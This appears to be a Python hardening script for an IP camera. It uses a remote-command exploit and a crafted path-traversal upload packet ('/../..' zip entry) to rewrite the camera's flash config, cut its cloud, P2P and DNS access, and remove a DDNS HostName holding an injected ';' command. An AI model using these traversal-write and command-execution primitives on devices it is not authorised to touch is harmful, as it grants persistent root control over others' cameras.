#!/usr/bin/env python3
import sys, os, time, json, gzip, base64, io, zipfile, struct
HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, HERE)
sys.path.insert(0, os.path.join(HERE, 'exploit'))
from dvrip import Dvrip
from cam_config import get, set_cfg, merge
import run_cmd
from cam_env import CAM_IP, USER, PASS

IPERF_PATH = '/../../var/tmp/mmcblock0/iperf/iperf'

def conn():
    d = Dvrip(host=CAM_IP, timeout=10)
    assert d.login(USER, PASS).get('Ret') == 100, 'login fail'
    return d

def rce(cmd, wait=4):
    out = run_cmd.run_cmd(cmd, wait=wait)
    return out or b''

def flash_cat(path):
    out = rce(f'/var/tmp/busybox base64 {path} 2>/dev/null || '
              f'/var/tmp/busybox od -v -An -tx1 {path}', wait=5)
    txt = out.decode('utf-8', 'replace')
    try:
        return base64.b64decode(''.join(txt.split()))
    except Exception:
        hexs = ''.join(c for c in txt if c in '0123456789abcdefABCDEF')
        return bytes.fromhex(hexs)

def flash_json_get(name):
    raw = flash_cat(f'/mnt/mtd/Config/Json/{name}')
    try:
        return json.loads(gzip.decompress(raw))
    except Exception:
        return json.loads(raw)

def upload_entry(d, entry, data):
    zbuf = io.BytesIO()
    z = zipfile.ZipFile(zbuf, 'w', zipfile.ZIP_STORED)
    z.writestr(entry, data)
    z.close()
    pkt = (b'\xff\x01\x00\x00' + struct.pack('<I', d.sid) + b'\x00' * 4 +
           struct.pack('<H', 0) + struct.pack('<H', 1540) +
           struct.pack('<I', len(zbuf.getvalue())) + zbuf.getvalue())
    d.s.sendall(pkt)
    head = d._recv(20)
    size = struct.unpack('<I', head[16:20])[0]
    d._recv(size)

def flash_put(path, data):
    d = conn()
    upload_entry(d, '/../..' + path, data)
    d.close()

def flash_json_put(name, obj):
    data = gzip.compress(json.dumps(obj).encode(), mtime=0)
    flash_put(f'/mnt/mtd/Config/Json/{name}', data)

def lockdown():
    print('[*] LOCKDOWN (flash-level, survives reboot)')

    try:
        nw = flash_json_get('NetWork')
        changed = []
        if isinstance(nw.get('Nat'), dict) and nw['Nat'].get('NatEnable'):
            nw['Nat']['NatEnable'] = False
            changed.append('Nat.NatEnable=false')
        if isinstance(nw.get('PMS'), dict):
            nw['PMS']['Enable'] = False
            changed.append('PMS.Enable=false')
        if isinstance(nw.get('OnlineUpgrade'), dict):
            nw['OnlineUpgrade']['Enable'] = False
            nw['OnlineUpgrade']['AutoCheck'] = False
            changed.append('OnlineUpgrade off')
        ddns = nw.get('NetDDNS')
        if isinstance(ddns, list):
            for e in ddns:
                if isinstance(e, dict):
                    if e.get('HostName', '').find(';') >= 0:
                        e['HostName'] = ''
                        changed.append('DDNS payload removed')
                    e['Enable'] = False
        flash_json_put('NetWork', nw)
        print('  [OK] Json/NetWork patched:', ', '.join(changed) or 'already clean')
    except Exception as e:
        print('  [!] NetWork patch failed:', e)

    try:
        flash_put('/mnt/mtd/Config/resolv.conf', b'nameserver 127.0.0.1\n')
        print('  [OK] resolv.conf -> blackhole (nameserver 127.0.0.1)')
    except Exception as e:
        print('  [!] resolv.conf failed:', e)

    try:
        d = conn()
        r = set_cfg(d, 'NetWork.DisableXmServerConn',
                    {'DisableAll': True, 'DisableDSS': True,
                     'DisableNAT': True, 'DisableRPS': True})
        print('  [%s] DisableXmServerConn runtime -> Ret %s'
              % ('OK' if r.get('Ret') == 100 else '??', r.get('Ret')))
        d.close()
    except Exception as e:
        print('  [!] DisableXmServerConn failed:', e)

    print('[*] killall -9 Sofia (restarts reading patched flash)...')
    try:
        rce('killall -9 Sofia; echo killed', wait=2)
    except Exception:
        pass
    print('[*] waiting ~50s...')
    time.sleep(50)
    verify()

def verify():
    for _ in range(8):
        try:
            d = conn()
            break
        except Exception:
            time.sleep(8)
    else:
        print('[!] cam did not come back - check manually')
        return
    nat = get(d, 'NetWork.Nat')
    print('\n[post-restart verification]')
    print('  NatEnable:', (nat or {}).get('NatEnable'))
    pms = get(d, 'NetWork.PMS')
    print('  PMS.Enable:', (pms or {}).get('Enable'))
    ddns = get(d, 'NetWork.NetDDNS')
    if isinstance(ddns, list) and ddns:
        print('  NetDDNS[0]:', json.dumps(ddns[0])[:130])
    d.close()
    print('\n[*] netstat (should have no :6510 or external conns):')
    out = rce('netstat -tn 2>/dev/null', wait=4)
    print(out.decode('utf-8', 'replace'))
    ext = [l.strip() for l in out.decode('utf-8', 'replace').splitlines()
           if ('ESTABLISHED' in l or 'SYN' in l) and '192.168.200.' not in l
           and '127.0.0.1' not in l]
    print('  external conns:', ext or 'NONE - cloud DEAD and persisted')
    print('\n[*] resolv.conf on flash:', rce('cat /mnt/mtd/Config/resolv.conf',
          wait=3).decode('utf-8', 'replace').strip())

def undo():
    print('[*] UNDO - restoring DNS + P2P')
    flash_put('/mnt/mtd/Config/resolv.conf',
              b'nameserver 8.8.8.8\nnameserver 192.168.200.1\n')
    nw = flash_json_get('NetWork')
    if isinstance(nw.get('Nat'), dict):
        nw['Nat']['NatEnable'] = True
    if isinstance(nw.get('PMS'), dict):
        nw['PMS']['Enable'] = True
    flash_json_put('NetWork', nw)
    print('[*] restarting Sofia...')
    try:
        rce('killall -9 Sofia; echo killed', wait=2)
    except Exception:
        pass
    print('[*] cloud returns in ~1min.')

if __name__ == '__main__':
    if '--undo' in sys.argv:
        undo()
    else:
        lockdown()
